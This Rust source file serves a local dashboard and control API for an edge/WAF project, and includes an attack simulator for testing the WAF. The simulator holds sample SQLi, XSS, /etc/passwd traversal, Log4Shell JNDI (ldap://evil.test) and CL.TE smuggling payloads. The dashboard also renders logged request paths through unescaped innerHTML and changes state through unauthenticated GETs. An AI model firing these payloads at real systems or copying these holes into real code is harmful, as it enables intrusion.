//! Embedded Local Real-Time NOC Web Dashboard & Control-Plane REST API.
//!
//! 100% self-contained zero-dependency HTML/CSS/JS running locally on `127.0.0.1`
//! ($0 spend, no external CDNs). Supports live telemetry polling, instant
//! Wegman-Carter M127 global cache purge, PoP failover toggles, WAF mode switching,
//! Edge KV writes, and live attack simulation against the local edge!

#![forbid(unsafe_code)]

use std::io::{Read, Write};
use std::net::{SocketAddr, TcpListener, TcpStream};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::Duration;

use aegis_tunnel::GossipOp;
use aegis_waf::{parse_http_request, ParseError};

use crate::cluster::AegisCluster;
use crate::http_client::{http_request, send_raw_http};

pub struct DashboardServer {
    pub listen_addr: SocketAddr,
    shutdown: Arc<AtomicBool>,
    thread: Option<thread::JoinHandle<()>>,
}

impl DashboardServer {
    pub fn spawn(bind_addr: SocketAddr, cluster: Arc<AegisCluster>) -> std::io::Result<Self> {
        let listener = TcpListener::bind(bind_addr)?;
        listener.set_nonblocking(true)?;
        let listen_addr = listener.local_addr()?;
        let shutdown = Arc::new(AtomicBool::new(false));

        let sd = Arc::clone(&shutdown);
        let thread = thread::spawn(move || {
            while !sd.load(Ordering::Relaxed) {
                match listener.accept() {
                    Ok((stream, _)) => {
                        let _ = stream.set_nonblocking(false);
                        let cl = Arc::clone(&cluster);
                        thread::spawn(move || handle_dash_conn(stream, &cl));
                    }
                    Err(ref e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        Ok(Self {
            listen_addr,
            shutdown,
            thread: Some(thread),
        })
    }

    pub fn stop(mut self) {
        self.shutdown.store(true, Ordering::Relaxed);
        if let Some(t) = self.thread.take() {
            let _ = t.join();
        }
    }
}

fn json_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for ch in s.chars() {
        match ch {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => {}
            c => out.push(c),
        }
    }
    out
}

fn query_param<'a>(query: &'a str, key: &str) -> Option<&'a str> {
    query.split('&').find_map(|pair| {
        let (k, v) = pair.split_once('=')?;
        if k == key {
            Some(v)
        } else {
            None
        }
    })
}

fn build_status_json(cluster: &AegisCluster) -> String {
    let pops = cluster.pop_telemetries();
    let dns = cluster.dns_engine.stats();
    let (routed, failovers, active_backends) = cluster.anycast_stats();
    let events = cluster.recent_events();

    let mut pops_json = String::from("[");
    for (i, p) in pops.iter().enumerate() {
        if i > 0 {
            pops_json.push(',');
        }
        let origins_csv = p.tunnel_origins.join(",");
        pops_json.push_str(&format!(
            "{{\"pop_id\":\"{}\",\"region\":\"{}\",\"healthy\":{},\"http_addr\":\"{}\",\"tunnel_addr\":\"{}\",\"total_requests\":{},\"origin_fetches\":{},\"worker_short_circuits\":{},\"cache_hits\":{},\"cache_misses\":{},\"cache_coalesced\":{},\"cache_entries\":{},\"cache_purges\":{},\"waf_blocked\":{},\"waf_fast_path\":{},\"ddos_challenged\":{},\"ddos_rate_limited\":{},\"ddos_l4_dropped\":{},\"gossip_verified\":{},\"gossip_rejected\":{},\"tunnel_origins\":\"{}\",\"tunnel_rotations\":{},\"tunnel_migrations\":{},\"p50_us\":{},\"p99_us\":{}}}",
            p.pop_id, p.region, p.healthy, p.http_addr, p.tunnel_addr,
            p.total_requests, p.origin_fetches, p.worker_short_circuits,
            p.cache_hits, p.cache_misses, p.cache_coalesced, p.cache_entries, p.cache_purges,
            p.waf_blocked, p.waf_fast_path, p.ddos_challenged, p.ddos_rate_limited, p.ddos_l4_dropped,
            p.gossip_verified, p.gossip_rejected, json_escape(&origins_csv),
            p.tunnel_rotations, p.tunnel_migrations, p.p50_us, p.p99_us
        ));
    }
    pops_json.push(']');

    let mut ev_json = String::from("[");
    for (i, e) in events.iter().rev().take(25).enumerate() {
        if i > 0 {
            ev_json.push(',');
        }
        ev_json.push_str(&format!(
            "{{\"pop\":\"{}\",\"ip\":\"{}\",\"kind\":\"{}\",\"detail\":\"{}\",\"path\":\"{}\"}}",
            json_escape(&e.pop_id),
            json_escape(&e.client_ip),
            json_escape(&e.kind),
            json_escape(&e.detail),
            json_escape(&e.path)
        ));
    }
    ev_json.push(']');

    let backends_csv = active_backends.join(",");
    let under_attack = cluster
        .pops
        .first()
        .is_some_and(|p| p.ddos.config_snapshot().under_attack_mode);
    let waf_mode = cluster
        .pops
        .first()
        .map(|p| format!("{:?}", p.waf.mode()))
        .unwrap_or_else(|| "Enforce".into());

    format!(
        "{{\"asm_backend\":\"{}\",\"edge_addr\":\"{}\",\"dns_addr\":\"{}\",\"anycast_routed\":{},\"anycast_failovers\":{},\"active_backends\":\"{}\",\"origin_hits\":{},\"under_attack_mode\":{},\"waf_mode\":\"{}\",\"dns\":{{\"total\":{},\"doh\":{},\"dnssec_signed\":{},\"any_refused\":{},\"blocked_nxdomain\":{}}},\"pops\":{},\"events\":{}}}",
        json_escape(aegis_asm::active_backend()),
        cluster.edge_addr,
        cluster.dns_addr,
        routed,
        failovers,
        json_escape(&backends_csv),
        cluster.origin_hit_count(),
        under_attack,
        waf_mode,
        dns.total_queries,
        dns.doh_queries,
        dns.dnssec_signed,
        dns.any_refused,
        dns.blocked_nxdomain,
        pops_json,
        ev_json
    )
}

const LIVERY_JPG: &[u8] = include_bytes!("../../../docs/assets/redeemed-aegis-livery.jpg");

fn handle_dash_conn(mut stream: TcpStream, cluster: &AegisCluster) {
    let _ = stream.set_read_timeout(Some(Duration::from_secs(3)));
    let mut buf = Vec::with_capacity(2048);
    let mut tmp = [0u8; 2048];
    let req = loop {
        match parse_http_request(&buf) {
            Ok((r, _)) => break r,
            Err(ParseError::Incomplete) => match stream.read(&mut tmp) {
                Ok(0) | Err(_) => return,
                Ok(n) => buf.extend_from_slice(&tmp[..n]),
            },
            Err(_) => return,
        }
    };

    if req.path == "/assets/livery.jpg" {
        let head = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\nContent-Length: {}\r\nCache-Control: public, max-age=86400\r\nConnection: close\r\n\r\n",
            LIVERY_JPG.len()
        );
        let _ = stream.write_all(head.as_bytes());
        let _ = stream.write_all(LIVERY_JPG);
        let _ = stream.flush();
        return;
    }

    let (status, ctype, body) = match req.path.as_str() {
        "/" => (200, "text/html; charset=utf-8", DASHBOARD_HTML.to_string()),
        "/api/status" => (200, "application/json", build_status_json(cluster)),
        "/api/purge" => {
            if let Some(tag) = query_param(&req.query, "tag") {
                cluster.broadcast_gossip(GossipOp::PurgeTag(tag.to_string()));
                (200, "application/json", format!("{{\"purged\":\"tag:{}\",\"auth\":\"wc_m127\"}}", json_escape(tag)))
            } else if let Some(url) = query_param(&req.query, "url") {
                cluster.broadcast_gossip(GossipOp::PurgeUrl(url.to_string()));
                (200, "application/json", format!("{{\"purged\":\"url:{}\",\"auth\":\"wc_m127\"}}", json_escape(url)))
            } else {
                cluster.broadcast_gossip(GossipOp::PurgeAll);
                (200, "application/json", "{\"purged\":\"all\",\"auth\":\"wc_m127\"}".into())
            }
        }
        "/api/toggle-pop" => {
            let id = query_param(&req.query, "id").unwrap_or("iad-01");
            let healthy = query_param(&req.query, "healthy").unwrap_or("true") == "true";
            let ok = cluster.set_pop_healthy(id, healthy);
            (200, "application/json", format!("{{\"pop\":\"{}\",\"healthy\":{},\"updated\":{}}}", json_escape(id), healthy, ok))
        }
        "/api/waf-mode" => {
            let mode = query_param(&req.query, "mode").unwrap_or("enforce");
            cluster.broadcast_gossip(GossipOp::SetWafMode(mode.to_string()));
            (200, "application/json", format!("{{\"waf_mode\":\"{}\",\"auth\":\"wc_m127\"}}", json_escape(mode)))
        }
        "/api/under-attack" => {
            let on = query_param(&req.query, "enabled").unwrap_or("false") == "true";
            cluster.set_under_attack_mode(on);
            (200, "application/json", format!("{{\"under_attack_mode\":{on}}}"))
        }
        "/api/kv" => {
            if let (Some(k), Some(v)) = (query_param(&req.query, "key"), query_param(&req.query, "val")) {
                cluster.broadcast_gossip(GossipOp::KvPut {
                    key: k.to_string(),
                    value: v.as_bytes().to_vec(),
                });
                (200, "application/json", format!("{{\"kv_put\":\"{}\",\"auth\":\"wc_m127\"}}", json_escape(k)))
            } else if let Some(k) = query_param(&req.query, "key") {
                let val = cluster
                    .pops
                    .first()
                    .and_then(|p| p.kv.get(k))
                    .map(|e| String::from_utf8_lossy(&e.value).into_owned())
                    .unwrap_or_default();
                (200, "application/json", format!("{{\"key\":\"{}\",\"value\":\"{}\"}}", json_escape(k), json_escape(&val)))
            } else {
                (400, "application/json", "{\"error\":\"specify ?key=...(&val=...)\"}".into())
            }
        }
        "/api/simulate-attack" => {
            let kind = query_param(&req.query, "kind").unwrap_or("sqli");
            let edge = cluster.edge_addr;
            let status_code = match kind {
                "sqli" => http_request(edge, "GET", "/users?id=1%20UN/**/ION%20SEL/**/ECT%20pass", &[("X-Aegis-Client-IP", "203.0.113.50")], &[])
                    .map(|r| r.status)
                    .unwrap_or(0),
                "xss" => http_request(edge, "GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", &[("X-Aegis-Client-IP", "203.0.113.51")], &[])
                    .map(|r| r.status)
                    .unwrap_or(0),
                "lfi" => http_request(edge, "GET", "/files/%252e%252e/%252e%252e/etc/passwd", &[("X-Aegis-Client-IP", "203.0.113.52")], &[])
                    .map(|r| r.status)
                    .unwrap_or(0),
                "log4shell" => http_request(edge, "GET", "/", &[("User-Agent", "${jndi:ldap://evil.test/x}"), ("X-Aegis-Client-IP", "203.0.113.53")], &[])
                    .map(|r| r.status)
                    .unwrap_or(0),
                "smuggle" => send_raw_http(
                    edge,
                    b"POST / HTTP/1.1\r\nHost: edge.aegis.local\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
                    Duration::from_secs(2),
                )
                .map(|r| r.status)
                .unwrap_or(0),
                "bot" => http_request(edge, "GET", "/api/catalog", &[("User-Agent", "sqlmap/1.8"), ("X-Aegis-Client-IP", "203.0.113.54")], &[])
                    .map(|r| r.status)
                    .unwrap_or(0),
                _ => http_request(edge, "GET", "/api/catalog", &[], &[])
                    .map(|r| r.status)
                    .unwrap_or(0),
            };
            (200, "application/json", format!("{{\"simulated\":\"{}\",\"edge_status\":{status_code}}}", json_escape(kind)))
        }
        _ => (404, "application/json", "{\"error\":\"not_found\"}".into()),
    };

    let resp = format!(
        "HTTP/1.1 {status} OK\r\nContent-Type: {ctype}\r\nContent-Length: {}\r\nCache-Control: no-store\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let _ = stream.write_all(resp.as_bytes());
    let _ = stream.flush();
}

const DASHBOARD_HTML: &str = r##"<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8"/>
<meta name="viewport" content="width=device-width,initial-scale=1"/>
<title>RedeemedAegis // future-proof infrastructure</title>
<style>
  :root{--bg:#060a14;--panel:#0d1424;--border:#2b2619;--gold:#d4af37;--gold-hi:#f3d77c;--amber:#f59e0b;--ok:#22c55e;--bad:#ef4444;--txt:#ece8dc;--mut:#9aa4b8}
  *{box-sizing:border-box;margin:0;padding:0}
  body{background:radial-gradient(circle at top,#11182c 0%,var(--bg) 55%);color:var(--txt);font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;padding:20px;line-height:1.45;min-height:100vh}
  header{display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid rgba(212,175,55,.35);padding-bottom:14px;margin-bottom:18px;flex-wrap:wrap;gap:14px}
  .brand{display:flex;align-items:center;gap:14px}
  .crest{width:76px;height:76px;border-radius:10px;border:1px solid rgba(212,175,55,.55);box-shadow:0 0 20px rgba(212,175,55,.22);object-fit:cover}
  h1{font-size:1.4rem;letter-spacing:1.2px;color:var(--gold-hi)}
  .tagline{font-size:.82rem;color:var(--gold);letter-spacing:.6px;margin-bottom:2px}
  .badge{background:rgba(212,175,55,.12);color:var(--gold-hi);padding:5px 12px;border-radius:5px;font-size:.78rem;border:1px solid rgba(212,175,55,.45)}
  .grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(210px,1fr));gap:12px;margin-bottom:18px}
  .card{background:var(--panel);border:1px solid rgba(212,175,55,.22);border-radius:8px;padding:14px;box-shadow:0 4px 16px rgba(0,0,0,.35)}
  .card h3{font-size:.73rem;color:var(--gold);text-transform:uppercase;letter-spacing:.8px;margin-bottom:6px}
  .val{font-size:1.6rem;font-weight:700;color:#fff}
  .sub{font-size:.75rem;color:var(--mut);margin-top:4px}
  .section{margin-bottom:18px}
  .section h2{font-size:1rem;color:var(--gold-hi);margin-bottom:10px;letter-spacing:.5px}
  .controls{display:flex;flex-wrap:wrap;gap:8px;margin-bottom:14px}
  button{background:#161f33;color:#f8f5ea;border:1px solid rgba(212,175,55,.35);padding:7px 12px;border-radius:6px;cursor:pointer;font-family:inherit;font-size:.8rem}
  button:hover{background:#24304a;border-color:var(--gold-hi)}
  button.danger{border-color:#991b1b;background:#450a0a}
  button.ok{border-color:#166534;background:#052e16}
  table{width:100%;border-collapse:collapse;background:var(--panel);border:1px solid rgba(212,175,55,.22);border-radius:8px;overflow:hidden;font-size:.8rem}
  th,td{padding:9px 10px;border-bottom:1px solid #1b2438;text-align:left}
  th{color:var(--gold);background:#0a101e;font-weight:600}
  .pill{padding:2px 8px;border-radius:999px;font-size:.72rem;font-weight:700}
  .up{background:#052e16;color:#4ade80;border:1px solid #166534}
  .down{background:#450a0a;color:#f87171;border:1px solid #991b1b}
  .feed{max-height:240px;overflow:auto}
</style>
</head>
<body>
<header>
  <div class="brand">
    <img class="crest" src="/assets/livery.jpg" alt="RedeemedAegis Baroque Heraldic Coat of Arms"/>
    <div>
      <h1>RedeemedAegis</h1>
      <div class="tagline">FUTURE-PROOF INFRASTRUCTURE &bull; HYPERSECURE ASSEMBLER EDGE CLOUD</div>
      <div class="sub">100% Local Loopback ($0 Spend) &bull; Noise_IK + Hybrid PQ-PSK Tunnels &bull; Wegman-Carter M127 Gossip &bull; Ed25519 DNSSEC</div>
    </div>
  </div>
  <div id="asm" class="badge">Loading ASM backend...</div>
</header>

<div class="grid" id="kpis"></div>

<div class="section">
  <h2>Control Plane Actions &amp; Live Attack Simulator</h2>
  <div class="controls">
    <button class="ok" onclick="hit('/api/simulate-attack?kind=clean')">Send Clean Traffic</button>
    <button class="danger" onclick="hit('/api/simulate-attack?kind=sqli')">Fire SQLi</button>
    <button class="danger" onclick="hit('/api/simulate-attack?kind=xss')">Fire XSS</button>
    <button class="danger" onclick="hit('/api/simulate-attack?kind=lfi')">Fire Double-Encoded LFI</button>
    <button class="danger" onclick="hit('/api/simulate-attack?kind=log4shell')">Fire Log4Shell</button>
    <button class="danger" onclick="hit('/api/simulate-attack?kind=smuggle')">Fire HTTP CL.TE Smuggle</button>
    <button class="danger" onclick="hit('/api/simulate-attack?kind=bot')">Fire SQLMap Bot</button>
    <button onclick="hit('/api/purge')">Global Cache Purge (M127 Gossip)</button>
    <button onclick="hit('/api/waf-mode?mode=enforce')">WAF: Enforce</button>
    <button onclick="hit('/api/waf-mode?mode=monitor')">WAF: Monitor</button>
    <button onclick="hit('/api/under-attack?enabled=true')">Under Attack: ON</button>
    <button onclick="hit('/api/under-attack?enabled=false')">Under Attack: OFF</button>
  </div>
</div>

<div class="section">
  <h2>Edge PoP Fleet (Maglev M=65537 Anycast Ring)</h2>
  <table>
    <thead><tr><th>PoP</th><th>Region</th><th>Status</th><th>Reqs</th><th>Cache H/M/Coal</th><th>WAF Blk/Fast</th><th>DDoS Ch/RL/L4</th><th>M127 Gossip</th><th>Origins</th><th>p50/p99</th><th>Failover</th></tr></thead>
    <tbody id="pops"></tbody>
  </table>
</div>

<div class="section">
  <h2>Live Security Event Feed (WAF / Anti-Smuggling / Bot Challenge / L4 Drops)</h2>
  <div class="feed">
    <table>
      <thead><tr><th>PoP</th><th>Client IP</th><th>Event</th><th>Path</th><th>Detail</th></tr></thead>
      <tbody id="events"></tbody>
    </table>
  </div>
</div>

<script>
async function hit(url){ await fetch(url); await refresh(); }
async function refresh(){
  const r = await fetch('/api/status');
  const d = await r.json();
  document.getElementById('asm').textContent = d.asm_backend;
  const totReqs = d.pops.reduce((a,p)=>a+p.total_requests,0);
  const totHits = d.pops.reduce((a,p)=>a+p.cache_hits,0);
  const totMiss = d.pops.reduce((a,p)=>a+p.cache_misses,0);
  const hitPct = (totHits+totMiss)>0 ? ((totHits*100)/(totHits+totMiss)).toFixed(1)+'%' : '0.0%';
  const totWaf = d.pops.reduce((a,p)=>a+p.waf_blocked,0);
  const totDdos = d.pops.reduce((a,p)=>a+p.ddos_challenged+p.ddos_rate_limited+p.ddos_l4_dropped,0);
  document.getElementById('kpis').innerHTML = `
    <div class="card"><h3>Anycast Edge Front-Door</h3><div class="val">${d.anycast_routed}</div><div class="sub">${d.edge_addr} &bull; Active: ${d.active_backends} &bull; Failovers: ${d.anycast_failovers}</div></div>
    <div class="card"><h3>Edge Cache Hit Ratio</h3><div class="val">${hitPct}</div><div class="sub">Hits: ${totHits} / Miss: ${totMiss} &bull; Origin Hits: ${d.origin_hits}</div></div>
    <div class="card"><h3>WAF + DDoS Defenses</h3><div class="val">${totWaf + totDdos}</div><div class="sub">WAF Blocked: ${totWaf} (${d.waf_mode}) &bull; DDoS: ${totDdos} &bull; UAM: ${d.under_attack_mode}</div></div>
    <div class="card"><h3>DNS / DoH / Ed25519 DNSSEC</h3><div class="val">${d.dns.total}</div><div class="sub">${d.dns_addr} &bull; DNSSEC: ${d.dns.dnssec_signed} &bull; DoH: ${d.dns.doh} &bull; ANY Ref: ${d.dns.any_refused}</div></div>
  `;
  document.getElementById('pops').innerHTML = d.pops.map(p=>`
    <tr>
      <td><b>${p.pop_id}</b></td>
      <td>${p.region}</td>
      <td><span class="pill ${p.healthy?'up':'down'}">${p.healthy?'HEALTHY':'DRAINED'}</span></td>
      <td>${p.total_requests}</td>
      <td>${p.cache_hits} / ${p.cache_misses} / ${p.cache_coalesced}</td>
      <td>${p.waf_blocked} / ${p.waf_fast_path}</td>
      <td>${p.ddos_challenged} / ${p.ddos_rate_limited} / ${p.ddos_l4_dropped}</td>
      <td>${p.gossip_verified} ok / ${p.gossip_rejected} rej</td>
      <td>${p.tunnel_origins}</td>
      <td>${p.p50_us}us / ${p.p99_us}us</td>
      <td><button onclick="hit('/api/toggle-pop?id=${p.pop_id}&healthy=${!p.healthy}')">${p.healthy?'Kill PoP':'Restore'}</button></td>
    </tr>
  `).join('');
  document.getElementById('events').innerHTML = d.events.length ? d.events.map(e=>`
    <tr><td>${e.pop}</td><td>${e.ip}</td><td><b>${e.kind}</b></td><td>${e.path}</td><td>${e.detail}</td></tr>
  `).join('') : '<tr><td colspan="5" style="color:#64748b">No security events yet — click an Attack Simulator button above!</td></tr>';
}
refresh();
setInterval(refresh, 1500);
</script>
</body>
</html>
"##;
